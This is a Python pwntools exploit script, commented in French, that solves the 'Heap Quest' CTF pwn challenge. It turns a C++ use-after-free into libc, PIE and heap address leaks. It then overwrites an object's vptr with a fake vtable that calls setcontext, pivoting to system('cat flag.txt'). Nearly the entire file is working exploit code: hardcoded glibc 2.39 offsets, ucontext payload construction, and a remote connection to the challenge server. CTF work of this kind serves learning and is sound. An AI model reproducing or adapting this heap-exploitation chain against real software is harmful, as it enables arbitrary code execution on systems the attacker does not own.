#!/usr/bin/env python3
"""
Exploit Heap Quest (pwn, BSides Algiers 2k26) — glibc 2.39 / C++ Rule of Three.

Principe :
  1. appraise(Chest c) reçoit un Chest par valeur. Le constructeur de copie par
     défaut copie le pointeur items, puis le destructeur du paramètre fait
     delete[] c.items sans que chests[idx].items soit remis à NULL -> UAF.
  2. Un chunk de taille 0x410 (chunk 0x420) libéré part dans l'unsorted bin :
     open_chest() sur le pointeur mort donne un leak de main_arena -> base libc.
  3. Recruter un héros fait allouer son objet (chunk 0x40) dans le chunk libéré :
     chests[0].items et l'objet Hero partagent la même adresse. open_chest()
     fuit alors le vptr (base PIE) et le pointeur SSO de std::string (adresse
     exacte du héros dans le tas).
  4. On écrase l'objet Hero via fill_chest() : on remplace son vptr par un faux
     vtable contenant setcontext. attack() appelle [vptr] avec rdi = héros.
     setcontext(rdi) restaure rdi/rsp/rip depuis notre ucontext et lance
     system("cat flag.txt").

Usage :
  python3 solve.py local
  python3 solve.py pwn-heapquest.challenges.bsides.shellmates.club:11406
"""
from pwn import *
import sys, os, zipfile, tempfile

context.arch = 'amd64'
context.log_level = 'info'

# Offsets pour la libc fournie (GNU C Library Ubuntu GLIBC 2.39-0ubuntu8.9)
UNSORTED_OFF   = 0x204b20   # fd/bk d'un chunk unsorted = main_arena + 0x60
WARRIOR_VT_OFF = 0x5c18     # vtable for Warrior + 0x10
SETCONTEXT_OFF = 0x4a960
SYSTEM_OFF     = 0x58750
EXIT_OFF       = 0xee300    # _exit


def start(target):
    if target == 'local':
        here = os.path.dirname(os.path.abspath(__file__))
        if os.path.exists(os.path.join(here, 'chall')):
            work = here
        else:
            work = tempfile.mkdtemp(prefix='heapquest_', dir='/tmp')
            with zipfile.ZipFile(os.path.join(here, 'dist.zip')) as z:
                z.extractall(work)
            os.chmod(os.path.join(work, 'chall'), 0o755)
            os.chmod(os.path.join(work, 'ld-linux-x86-64.so.2'), 0o755)
        if not os.path.exists(os.path.join(work, 'flag.txt')):
            with open(os.path.join(work, 'flag.txt'), 'w') as f:
                f.write('shellmates{LOCAL_TEST_FLAG}\n')
        return process(['./ld-linux-x86-64.so.2', '--library-path', '.', './chall'], cwd=work)
    host, port = target.rsplit(':', 1)
    return remote(host, int(port))


def wait_menu(p):
    p.recvuntil(b'> ')


def new_chest(p, idx, size):
    wait_menu(p); p.sendline(b'5')
    p.recvuntil(b'Chest index: '); p.sendline(str(idx).encode())
    p.recvuntil(b'Size: '); p.sendline(str(size).encode())
    p.recvuntil(b'Chest placed.\n')


def open_chest(p, idx, size):
    wait_menu(p); p.sendline(b'6')
    p.recvuntil(b'Chest index: '); p.sendline(str(idx).encode())
    p.recvuntil(b'Contents: ')
    data = p.recvn(size)
    p.recvuntil(b'\n')
    return data


def appraise(p, idx):
    wait_menu(p); p.sendline(b'8')
    p.recvuntil(b'Chest index: '); p.sendline(str(idx).encode())
    p.recvuntil(b'gold.\n')


def recruit(p, cls, name):
    wait_menu(p); p.sendline(b'1')
    p.recvuntil(b'Class (1. Warrior  2. Mage  3. Archer): '); p.sendline(str(cls).encode())
    p.recvuntil(b'Name length: '); p.sendline(str(len(name)).encode())
    p.recvuntil(b'Name: '); p.send(name)
    p.recvuntil(b'joined the party.\n')


def fill_chest(p, idx, data, size):
    wait_menu(p); p.sendline(b'7')
    p.recvuntil(b'Chest index: '); p.sendline(str(idx).encode())
    p.recvuntil(b'Contents: ')
    p.send(data.ljust(size, b'\x00'))
    p.recvuntil(b'Chest filled.\n')


def main():
    target = sys.argv[1] if len(sys.argv) > 1 else 'local'
    p = start(target)
    SIZE = 0x410

    # 1) Chest 0 = cible, chest 1 = garde-fou (empêche la fusion avec le top).
    new_chest(p, 0, SIZE)
    new_chest(p, 1, SIZE)

    # 2) Appraise copie le Chest par valeur et libère items -> UAF, chunk unsorted.
    appraise(p, 0)

    # 3) Fuite libc depuis le unsorted bin.
    leak = open_chest(p, 0, SIZE)
    libc_base = u64(leak[0:8]) - UNSORTED_OFF
    log.info(f'libc leak = {u64(leak[0:8]):#x} -> libc_base = {libc_base:#x}')

    # 4) Le héros (new Warrior) réutilise le début du chunk libéré de chest 0.
    recruit(p, 1, b'AAAA')

    # 5) Le contenu du héros est lisible via chest 0 : vptr (PIE) + ptr SSO (heap).
    leak2 = open_chest(p, 0, SIZE)
    vptr = u64(leak2[0x00:0x08])
    sso_ptr = u64(leak2[0x08:0x10])
    pie_base = vptr - WARRIOR_VT_OFF
    hero = sso_ptr - 0x18
    log.info(f'vptr={vptr:#x} pie_base={pie_base:#x} sso_ptr={sso_ptr:#x} hero={hero:#x}')
    assert leak2[0x40:0x48] == p64(hero), 'party->members[0] inattendu'

    # 6) ucontext + faux vtable dans le chunk du héros.
    VTABLE = 0x300
    FPSTATE = 0x180
    STACK = 0x288   # 0x288 % 16 == 8 : alignement ABI attendu à l'entrée de system()
    CMD = 0x380

    payload = bytearray(SIZE)
    def q(off, val):
        payload[off:off+8] = p64(val)

    q(0x00, hero + VTABLE)           # vptr -> faux vtable
    q(0x40, hero)                    # party->members[0], à préserver (offset 0x40)
    q(0x68, hero + CMD)              # ucontext: rdi = "cat flag.txt"
    q(0xa0, hero + STACK)            # ucontext: rsp
    q(0xa8, libc_base + SYSTEM_OFF)  # ucontext: rip = system
    q(0xe0, hero + FPSTATE)          # ucontext: fpstate lisible
    payload[0x1c0:0x1c4] = p32(0x1f80)  # ucontext: mxcsr valide
    q(STACK, libc_base + EXIT_OFF)   # retour de system -> _exit
    q(VTABLE, libc_base + SETCONTEXT_OFF)
    payload[CMD:CMD+len(b'cat flag.txt\x00')] = b'cat flag.txt\x00'

    # 7) Écraser l'objet Hero par l'UAF puis déclencher attack().
    fill_chest(p, 0, bytes(payload), SIZE)
    wait_menu(p); p.sendline(b'4')
    p.recvuntil(b'Hero index: '); p.sendline(b'0')

    out = p.recvall(timeout=5)
    print(out.decode(errors='replace'))
    p.close()


if __name__ == '__main__':
    main()
